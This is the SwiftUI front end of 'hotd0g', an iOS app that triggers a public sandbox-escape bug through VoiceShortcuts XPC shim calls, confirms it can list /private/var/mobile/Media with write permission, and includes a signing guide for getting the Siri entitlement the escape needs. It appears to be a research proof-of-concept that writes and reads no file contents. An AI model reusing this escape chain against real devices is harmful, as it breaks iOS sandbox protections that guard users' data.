//
//  ContentView.swift
//  hotd0g
//
//  One-button sandbox escape checker built on the public hotd0g bug
//  (Simon Münch / lostfnm, GPL-3.0; see LICENSE and README.md).
//
//  It reaches /private/var/mobile/Media from inside the app sandbox,
//  verifies the reach actually worked, and only then logs the proof
//  line. It never writes outside the sandbox, never reads file
//  contents, and never touches other apps' containers.
//

import SwiftUI

/// Captures the shim's logger block into an observable string for the UI.
final class Console: ObservableObject {
    @Published var output = ""

    func start() {
        hd_set_logger { [weak self] line in
            let text = line ?? ""
            DispatchQueue.main.async { self?.append(text) }
        }
    }

    func append(_ line: String) {
        output += line + "\n"
    }
}

struct CheckRecord: Codable, Identifiable {
    var id = UUID()
    var date: Date
    var pwned: Bool
    var summary: String
}

/// Liquid Glass card on iOS 26+, material card before that.
struct GlassCard: ViewModifier {
    func body(content: Content) -> some View {
        if #available(iOS 26.0, *) {
            content.glassEffect(.regular, in: .rect(cornerRadius: 20))
        } else {
            content.background(.ultraThinMaterial, in: RoundedRectangle(cornerRadius: 20))
        }
    }
}

extension View {
    func glassCard() -> some View { modifier(GlassCard()) }
}

struct ContentView: View {
    @StateObject private var console = Console()
    @State private var running = false
    @State private var pwned: Bool? = nil
    @State private var showGuide = false
    @State private var history: [CheckRecord] = []
    @State private var identityLine = ""

    private let target = "/private/var/mobile/Media"

    var body: some View {
        NavigationStack {
            ScrollView {
                VStack(spacing: 16) {
                    header
                    statusCard
                    runButton
                    logCard
                    if !history.isEmpty { historyCard }
                }
                .padding()
            }
            .background(
                LinearGradient(colors: [.green.opacity(0.18), .clear, .orange.opacity(0.14)],
                               startPoint: .topLeading, endPoint: .bottomTrailing)
                    .ignoresSafeArea()
            )
            .navigationTitle("hotd0g")
            .navigationBarTitleDisplayMode(.inline)
            .toolbar {
                ToolbarItem(placement: .topBarTrailing) {
                    Button {
                        showGuide = true
                    } label: {
                        Image(systemName: "questionmark.circle")
                    }
                    .accessibilityLabel("Signing guide")
                }
            }
            .sheet(isPresented: $showGuide) { guide }
            .onAppear {
                console.start()
                loadHistory()
                refreshIdentity()
            }
        }
    }

    private var header: some View {
        VStack(spacing: 6) {
            Text(pwned == true ? "pwnd" : "hotd0g")
                .font(.system(size: 48, weight: .bold, design: .monospaced))
                .foregroundStyle(pwned == true ? .green : .primary)
            Text("Sandbox escape checker. Reaches \(target) from inside the app sandbox and verifies it. Nothing is written and no file contents are read.")
                .font(.footnote)
                .foregroundStyle(.secondary)
                .multilineTextAlignment(.center)
        }
        .frame(maxWidth: .infinity)
        .padding(.vertical, 8)
    }

    private var statusCard: some View {
        VStack(alignment: .leading, spacing: 8) {
            Label(statusTitle, systemImage: statusIcon)
                .font(.headline)
                .foregroundStyle(statusColor)
            if !identityLine.isEmpty {
                Text(identityLine)
                    .font(.system(.footnote, design: .monospaced))
                    .foregroundStyle(.secondary)
                    .textSelection(.enabled)
            }
        }
        .frame(maxWidth: .infinity, alignment: .leading)
        .padding()
        .glassCard()
    }

    private var statusTitle: String {
        if running { return "Running the check…" }
        switch pwned {
        case .some(true): return "hello iPhone you're pwnd"
        case .some(false): return "Not pwnd on this run"
        case .none: return "Not checked yet"
        }
    }

    private var statusIcon: String {
        if running { return "hourglass" }
        switch pwned {
        case .some(true): return "checkmark.seal.fill"
        case .some(false): return "xmark.seal.fill"
        case .none: return "questionmark.circle"
        }
    }

    private var statusColor: Color {
        if running { return .orange }
        switch pwned {
        case .some(true): return .green
        case .some(false): return .red
        case .none: return .secondary
        }
    }

    private var runButton: some View {
        Button {
            runProof()
        } label: {
            Label(running ? "Running…" : "Pwn this iPhone",
                  systemImage: "bolt.fill")
                .font(.headline)
                .frame(maxWidth: .infinity)
                .padding(.vertical, 10)
        }
        .buttonStyle(.borderedProminent)
        .tint(.green)
        .disabled(running)
    }

    private var logCard: some View {
        VStack(alignment: .leading, spacing: 10) {
            HStack {
                Label("Log", systemImage: "terminal")
                    .font(.headline)
                Spacer()
                Button("Copy") { UIPasteboard.general.string = console.output }
                    .disabled(console.output.isEmpty)
                if !console.output.isEmpty {
                    ShareLink(item: console.output) { Text("Share") }
                }
                Button("Clear") {
                    console.output = ""
                    pwned = nil
                }
                .disabled(running)
            }
            ScrollViewReader { proxy in
                ScrollView {
                    Text(console.output.isEmpty ? "Log is empty. Tap the button." : console.output)
                        .font(.system(.footnote, design: .monospaced))
                        .textSelection(.enabled)
                        .fixedSize(horizontal: false, vertical: true)
                        .frame(maxWidth: .infinity, alignment: .leading)
                        .id("bottom")
                }
                .frame(height: 280)
                .onChange(of: console.output) { _, _ in
                    withAnimation { proxy.scrollTo("bottom", anchor: .bottom) }
                }
            }
        }
        .padding()
        .glassCard()
    }

    private var historyCard: some View {
        VStack(alignment: .leading, spacing: 10) {
            HStack {
                Label("Check history", systemImage: "clock.arrow.circlepath")
                    .font(.headline)
                Spacer()
                Button("Clear history", role: .destructive) {
                    history = []
                    saveHistory()
                }
                .font(.footnote)
            }
            ForEach(history.prefix(10)) { record in
                HStack(spacing: 10) {
                    Image(systemName: record.pwned ? "checkmark.seal.fill" : "xmark.seal.fill")
                        .foregroundStyle(record.pwned ? .green : .red)
                    VStack(alignment: .leading, spacing: 2) {
                        Text(record.pwned ? "pwnd" : "not pwnd")
                            .font(.subheadline.weight(.semibold))
                        Text(record.summary)
                            .font(.footnote)
                            .foregroundStyle(.secondary)
                    }
                    Spacer()
                    Text(record.date, style: .date)
                        .font(.footnote)
                        .foregroundStyle(.secondary)
                }
            }
        }
        .frame(maxWidth: .infinity, alignment: .leading)
        .padding()
        .glassCard()
    }

    private var guide: some View {
        NavigationStack {
            List {
                Section("Why signing matters") {
                    Text("VoiceShortcuts XPC rejects apps without the Siri entitlement. Every message fails with NSCocoaErrorDomain 4097, even though the bug itself is present.")
                    Text("com.apple.developer.siri must be in the app signature AND authorized by the provisioning profile, and the bundle ID must match the profile App ID exactly. A mismatch still installs and still shows siri=1, but the daemon drops the connection.")
                }
                Section("Checklist") {
                    Label("Paid developer certificate (free Apple ID certs cannot carry Siri)", systemImage: "1.circle")
                    Label("Siri capability enabled on the App ID", systemImage: "2.circle")
                    Label("Provisioning profile regenerated after enabling Siri", systemImage: "3.circle")
                    Label("Bundle ID identical to the profile App ID", systemImage: "4.circle")
                    Label("Custom entitlements kept by the signer, not stripped", systemImage: "5.circle")
                    Label("Installed directly on the Home Screen, not in a container app", systemImage: "6.circle")
                }
                Section("Reading the log") {
                    Text("siri=0 means the entitlement was stripped or never added. siri=1 with 4097 on every message usually means the bundle ID does not match the profile. probe resolve replied means the daemon accepted the connection and the escape path is live.")
                }
            }
            .navigationTitle("Signing guide")
            .navigationBarTitleDisplayMode(.inline)
            .toolbar {
                ToolbarItem(placement: .topBarTrailing) {
                    Button("Done") { showGuide = false }
                }
            }
        }
    }

    // MARK: - identity and history

    private func refreshIdentity() {
        DispatchQueue.global(qos: .utility).async {
            let identity = asDict(hd_identity())
            let line = "\(modelName(identity.str("machine"))) | iOS \(identity.str("os")) (\(identity.str("build"))) | bundle \(identity.str("bundleID")) | siri=\(identity.bool("siriEntitlement") ? 1 : 0)"
            DispatchQueue.main.async { identityLine = line }
        }
    }

    private func loadHistory() {
        guard let data = UserDefaults.standard.data(forKey: "checkHistory"),
              let records = try? JSONDecoder().decode([CheckRecord].self, from: data)
        else { return }
        history = records
    }

    private func saveHistory() {
        if let data = try? JSONEncoder().encode(history) {
            UserDefaults.standard.set(data, forKey: "checkHistory")
        }
    }

    // MARK: - proof

    private func runProof() {
        running = true
        pwned = nil
        // The shim waits on XPC replies with semaphores, so it must not
        // run on the main thread.
        DispatchQueue.global(qos: .userInitiated).async {
            let ok = proof()
            DispatchQueue.main.async {
                running = false
                pwned = ok
                history.insert(CheckRecord(date: Date(), pwned: ok, summary: identityLine), at: 0)
                history = Array(history.prefix(50))
                saveHistory()
            }
        }
    }

    /// Returns true only when every check passes. The proof line is
    /// logged last, and only on full success.
    private func proof() -> Bool {
        func log(_ line: String) {
            DispatchQueue.main.async { console.append(line) }
        }
        func fail(_ why: String) -> Bool {
            log("FAILED: \(why)")
            log("not pwnd (the bug may be patched on this iOS build)")
            return false
        }

        let identity = asDict(hd_identity())
        let machine = identity.str("machine")
        log("device: \(modelName(machine)) (\(machine))")
        log("iOS: \(identity.str("os")) (build \(identity.str("build")))")
        log("identity: bundle=\(identity.str("bundleID")) uid=\(identity["uid"] ?? "?") siri=\(identity.bool("siriEntitlement") ? 1 : 0)")
        if !identity.bool("siriEntitlement") {
            log("WARNING: com.apple.developer.siri missing from signature, VoiceShortcuts XPC will reject with 4097")
        }

        // Baseline: what the sandbox allows before the bug is used.
        let before = asDict(hd_status(target))
        log("before: exists=\(before.bool("exists")) readable=\(before.bool("readable")) writable=\(before.bool("writable")) listable=\(before.bool("listable")) errno=\(before["errnoValue"] ?? "?")")

        let connect = asDict(hd_connect())
        log("connect: ok=\(connect.bool("ok")) control=\(connect.str("control"))")
        if !connect.bool("ok") {
            log("control call failed, trying the grant anyway")
        }

        let grant = asDict(hd_photos_grant(target))
        let resolvedRaw = grant.str("url")
        // The traversal comes back uncanonicalized and /var is a symlink
        // to /private/var; normalize both sides before comparing.
        func norm(_ path: String) -> String {
            var out = (path as NSString).standardizingPath
            if out.hasPrefix("/private/") { out = String(out.dropFirst("/private".count)) }
            return out
        }
        let resolved = norm(resolvedRaw)
        log("grant: ok=\(grant.bool("ok")) state=\(grant.str("state")) resolved=\(resolvedRaw.isEmpty ? "?" : resolvedRaw) token=\(grant.str("tokenClass"))")
        if resolved != resolvedRaw { log("resolved canonical: \(resolved)") }
        guard grant.bool("ok") else {
            let detail = grant.str("error")
            return fail("grant refused\(detail.isEmpty ? "" : ": \(detail)")")
        }
        guard resolved == norm(target) else {
            return fail("resolved path \(resolved) is not \(target)")
        }

        // Verify the reach from this process: permission query plus a
        // directory listing (names/count only, no file contents).
        let after = asDict(hd_status(resolved))
        log("after: exists=\(after.bool("exists")) readable=\(after.bool("readable")) writable=\(after.bool("writable")) listable=\(after.bool("listable")) entries=\(after["entryCount"] ?? "?")")
        guard after.bool("exists"), after.bool("listable") else {
            return fail("resolved path is not listable from this process")
        }
        guard after.bool("writable") else {
            return fail("resolved path is not writable (W_OK denied)")
        }

        let list = asDict(hd_list(resolved))
        let entries = list["entries"] as? [Any] ?? []
        log("list: ok=\(list.bool("ok")) entries=\(entries.count)")
        guard list.bool("ok") else {
            return fail("listing \(resolved) failed: errno=\(list["errnoValue"] ?? "?")")
        }

        log("sandbox escape verified: \(target) reached, listed \(entries.count) entries, W_OK granted, nothing written")
        log("hello iPhone you're pwnd")
        return true
    }
}

/// Small helpers to read the shim's NSDictionary results.
private func asDict(_ v: Any?) -> [AnyHashable: Any] { v as? [AnyHashable: Any] ?? [:] }

private extension Dictionary where Key == AnyHashable {
    func str(_ k: String) -> String { self[k] as? String ?? "" }
    func bool(_ k: String) -> Bool { self[k] as? Bool ?? false }
}

/// Marketing name for the machine identifier, recent models; falls back
/// to the identifier itself for anything unmapped.
private func modelName(_ machine: String) -> String {
    let names: [String: String] = [
        "iPhone18,1": "iPhone 17 Pro",
        "iPhone18,2": "iPhone 17 Pro Max",
        "iPhone18,3": "iPhone 17",
        "iPhone18,4": "iPhone Air",
        "iPhone18,5": "iPhone 17e",
        "iPhone17,1": "iPhone 16 Pro",
        "iPhone17,2": "iPhone 16 Pro Max",
        "iPhone17,3": "iPhone 16",
        "iPhone17,4": "iPhone 16 Plus",
        "iPhone17,5": "iPhone 16e",
        "iPhone16,1": "iPhone 15 Pro",
        "iPhone16,2": "iPhone 15 Pro Max",
        "iPhone15,4": "iPhone 15",
        "iPhone15,5": "iPhone 15 Plus",
    ]
    return names[machine] ?? machine
}
